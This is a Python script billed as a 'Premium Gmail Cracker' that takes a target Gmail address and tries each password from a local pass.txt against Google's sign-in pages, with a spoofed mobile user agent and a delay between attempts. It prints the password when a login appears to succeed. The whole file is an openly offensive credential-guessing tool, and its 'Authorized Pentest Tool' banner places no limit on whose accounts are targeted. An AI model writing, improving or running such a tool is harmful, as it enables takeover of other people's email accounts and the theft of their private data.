#!/usr/bin/env python3
# tanzu gmail v3.0 - Premium Gmail Cracker ✨

import os
import requests
import time
import sys
import re
from colorama import init, Fore, Back, Style

# تفعيل الألوان
init(autoreset=True)

def banner():
    print(f"""
{Fore.CYAN}{Style.BRIGHT}
╔══════════════════════════════════════════════════════════════════════╗
║                        TTTTT  AAAAA  N   N  ZZZZZ  U   U             ║
║                          T   A   A  NN  N     Z    U   U             ║
║                          T   AAAAA  N N N    Z     U   U             ║
║                          T   A   A  N  NN    Z      U U              ║
║                          T   A   A  N   N   ZZZZZ   UUU              ║
║                                                                      ║
║  {Fore.YELLOW}{Style.BRIGHT}✨ Premium Gmail Account Cracker v1.0 ✨{Fore.CYAN}              ║
║  {Fore.WHITE}💎 Created by @nair.aep - Authorized Pentest Tool 💎{Fore.CYAN}             ║
╚══════════════════════════════════════════════════════════════════════╝
{Fore.RESET}
    """)

def loading_animation():
    chars = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"
    for i in range(20):
        sys.stdout.write(f'\r{Fore.GREEN}[{Style.BRIGHT}Loading...{Style.RESET_ALL} {Fore.CYAN}{chars[i % len(chars)]}{Style.RESET_ALL}]')
        sys.stdout.flush()
        time.sleep(0.1)
    print(f'\r{Fore.GREEN}✓ Ready!{Style.RESET_ALL}                    \n')

def test_pass(email, password):
    try:
        session = requests.Session()
        session.headers = {
            'User-Agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15',
            'Accept': 'text/html,application/xhtml+xml,*/*;q=0.9',
            'Accept-Language': 'en-US,en;q=0.9',
            'Referer': 'https://accounts.google.com/',
        }
        
        print(f'{Fore.YELLOW}🔍 [{password}]{Style.RESET_ALL}', end=' ', flush=True)
        
        # Step 1: Email check
        r1 = session.get('https://accounts.google.com/signin/v2/identifier?continue=https://mail.google.com/mail/&emr=1&osid=1&flowName=GlifWebSignIn&flowEntry=ServiceLogin')
        
        # Step 2: POST login
        data = {
            'identifier': email,
            'FlowName': 'GlifWebSignIn',
            'FlowEntry': 'ServiceLogin',
            'osid': '1',
            'continue': 'https://mail.google.com/mail/u/0/',
            'service': 'mail'
        }
        r2 = session.post(r1.url, data=data, allow_redirects=True)
        
        if 'password' not in r2.text.lower():
            return False
        
        # Step 3: Password POST
        data_pass = {
            'identifier': email,
            'password': password,
            'service': 'mail',
            'continue': 'https://mail.google.com/mail/u/0/'
        }
        
        r3 = session.post(r2.url, data=data_pass, allow_redirects=True)
        
        # Advanced success detection
        success_patterns = [
            r'mail\.google\.com/mail/',
            r'/mail/u/\d+/#inbox',
            r'"inbox"',
            r'gmail-compose',
            r'https://accounts\.google\.com/signin/success'
        ]
        
        fail_patterns = [
            r'Wrong password',
            r'The password you entered is incorrect',
            r'passwordIncorrect',
            r'Try again later'
        ]
        
        content = r3.text.lower() + r3.url.lower()
        
        is_success = any(re.search(p, content) for p in success_patterns)
        is_fail = any(re.search(p, content) for p in fail_patterns)
        
        if is_success and not is_fail:
            print(f'\n{Style.BRIGHT}')
            print(f"{Fore.GREEN}{'='*60}")
            print(f"{Fore.RED}🎉🎉 PASSWORD FOUND! 🎉🎉{Style.RESET_ALL}")
            print(f"{Fore.CYAN}📧 Email:{Style.RESET_ALL} {Fore.WHITE}{Style.BRIGHT}{email}{Style.RESET_ALL}")
            print(f"{Fore.CYAN}🔓 Password:{Style.RESET_ALL} {Fore.YELLOW}{Style.BRIGHT}{password}{Style.RESET_ALL}")
            print(f"{Fore.CYAN}🌐 Status:{Style.RESET_ALL} {Fore.GREEN}SUCCESS{Style.RESET_ALL} ({r3.status_code})")
            print(f"{Fore.GREEN}{'='*60}{Style.RESET_ALL}")
            print(f"{Style.BRIGHT}\a🎊 CRACKED! 🎊{Style.RESET_ALL}")
            return True
        
        print(f'{Fore.RED}✗{Style.RESET_ALL}')
        return False
        
    except:
        print(f'{Fore.RED}⚠️{Style.RESET_ALL}')
        return False

def main():
    banner()
    loading_animation()
    
    try:
        email = input(f"{Fore.MAGENTA}{Style.BRIGHT}🎯 Enter Gmail: {Style.RESET_ALL}").strip()
        if '@' not in email.lower():
            email += '@gmail.com'
        
        print(f"{Fore.CYAN}📧 Target: {Style.BRIGHT}{email}{Style.RESET_ALL}")
        
        if not os.path.exists('pass.txt'):
            print(f"{Fore.RED}❌ pass.txt not found!{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}💡 Create pass.txt with passwords (one per line){Style.RESET_ALL}")
            return
        
        with open('pass.txt', 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [p.strip() for p in f if p.strip()]
        
        print(f"{Fore.GREEN}📦 Loaded: {Style.BRIGHT}{len(passwords)} passwords{Style.RESET_ALL}")
        print(f"{Fore.BLUE}⚡ Starting attack...{Style.RESET_ALL}\n")
        
        found = False
        for i, password in enumerate(passwords, 1):
            sys.stdout.write(f'\r{Fore.CYAN}[{Style.BRIGHT}{i:3d}/{len(passwords):3d}{Style.RESET_ALL}{Fore.CYAN}] {Style.RESET_ALL}')
            sys.stdout.flush()
            
            if test_pass(email, password):
                found = True
                break
            
            time.sleep(1.5)
        
        if not found:
            print(f'\n{Fore.RED}❌ No password found in list{Style.RESET_ALL}')
            print(f"{Fore.YELLOW}💡 Add more passwords to pass.txt{Style.RESET_ALL}")
    
    except KeyboardInterrupt:
        print(f'\n{Fore.YELLOW}🛑 Stopped by user{Style.RESET_ALL}')
    except Exception as e:
        print(f'\n{Fore.RED}❌ Error: {e}{Style.RESET_ALL}')

if __name__ == "__main__":
    main()
